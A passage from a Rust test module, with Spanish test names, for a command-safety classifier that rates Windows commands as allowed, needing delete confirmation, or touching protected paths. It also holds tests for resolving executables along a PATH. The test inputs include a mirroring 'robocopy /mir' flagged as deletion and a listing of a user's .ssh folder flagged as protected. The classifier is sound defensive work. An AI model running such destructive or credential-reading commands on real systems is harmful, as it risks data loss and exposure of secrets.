        assert_eq!(risk(r"notepad C:\Users\x\Documents\a.txt"), Risk::Allow);
    }

    #[test]
    fn un_modificador_no_es_una_ruta_y_robocopy_mir_sigue_siendo_delete() {
        let delete = Risk::Confirm(Reason::Delete);
        assert_eq!(risk("robocopy /mir a b"), delete);
        assert_eq!(risk(r"robocopy /mir C:\Users\x\Documents C:\Temp"), delete);
        assert_eq!(risk("dir /a:h /o:n"), Risk::Allow);
    }

    #[test]
    fn un_comodin_se_mira_por_su_carpeta() {
        assert_eq!(risk(r"type C:\Users\x\Documents\*.txt"), Risk::Allow);
        assert_eq!(risk(r"dir C:\Users\x\.ssh\*.pub"), PROT);
    }

    // ---- run_plan ----

    fn exists_in(files: &'static [&'static str]) -> impl Fn(&str) -> bool {
        move |p: &str| files.iter().any(|f| f.eq_ignore_ascii_case(p))
    }

    const DIRS: [&str; 3] = [
        r"C:\Windows\System32",
        r"C:\Windows",
        r"C:\Program Files\Git\cmd",
    ];

    #[test]
    fn dir_type_echo_y_where_son_ordenes_internas() {
        let exists = exists_in(&[]);
        for (argv0, name) in [
            ("dir", "dir"),
            ("DIR", "dir"),
            ("type", "type"),
            ("Echo", "echo"),
            ("where", "where"),
        ] {
            assert_eq!(
                run_plan(argv0, &DIRS, &exists),
                RunPlan::Internal(name),
                "{argv0}"
            );
        }
    }

    #[test]
    fn una_orden_interna_gana_aunque_haya_un_exe_con_su_nombre() {
        let exists = exists_in(&[
            r"C:\Windows\System32\where.exe",
            r"C:\Windows\System32\dir.exe",
        ]);
        assert_eq!(
            run_plan("where", &DIRS, &exists),
            RunPlan::Internal("where")
        );
        assert_eq!(run_plan("dir", &DIRS, &exists), RunPlan::Internal("dir"));
    }

    #[test]
    fn un_externo_va_con_la_ruta_absoluta_del_path_del_sistema() {
        let exists = exists_in(&[r"c:\program files\git\cmd\git.exe"]);
        let want = RunPlan::External {
            abs: r"C:\Program Files\Git\cmd\git.exe".into(),
        };
        assert_eq!(run_plan("git", &DIRS, &exists), want);
        assert_eq!(run_plan("git.exe", &DIRS, &exists), want);
    }

    #[test]
    fn gana_el_primer_directorio_del_path() {
        let exists = exists_in(&[
            r"C:\Windows\System32\git.exe",
            r"C:\Program Files\Git\cmd\git.exe",
        ]);
        assert_eq!(
            run_plan("git", &DIRS, &exists),
            RunPlan::External {
                abs: r"C:\Windows\System32\git.exe".into()
            }
        );
    }

    #[test]
    fn un_directorio_con_barra_final_no_duplica_la_barra() {
        let exists = exists_in(&[r"C:\Tools\x.exe"]);
        assert_eq!(
            run_plan("x", &[r"C:\Tools\"], &exists),
            RunPlan::External {
                abs: r"C:\Tools\x.exe".into()
            }
        );
    }

    #[test]
    fn lo_que_no_esta_o_no_es_exe_no_se_encuentra() {
        let exists = exists_in(&[
            r"C:\Windows\System32\x.bat",
            r"C:\Windows\System32\y.cmd",
            r"C:\Windows\System32\z",
        ]);
        for argv0 in ["nada", "x.bat", "y.cmd", "z", "x", ""] {
            assert_eq!(
                run_plan(argv0, &DIRS, &exists),
                RunPlan::NotFound,
                "{argv0:?}"
            );
        }
        assert_eq!(run_plan("git", &[], &exists_in(&[])), RunPlan::NotFound);
    }
}
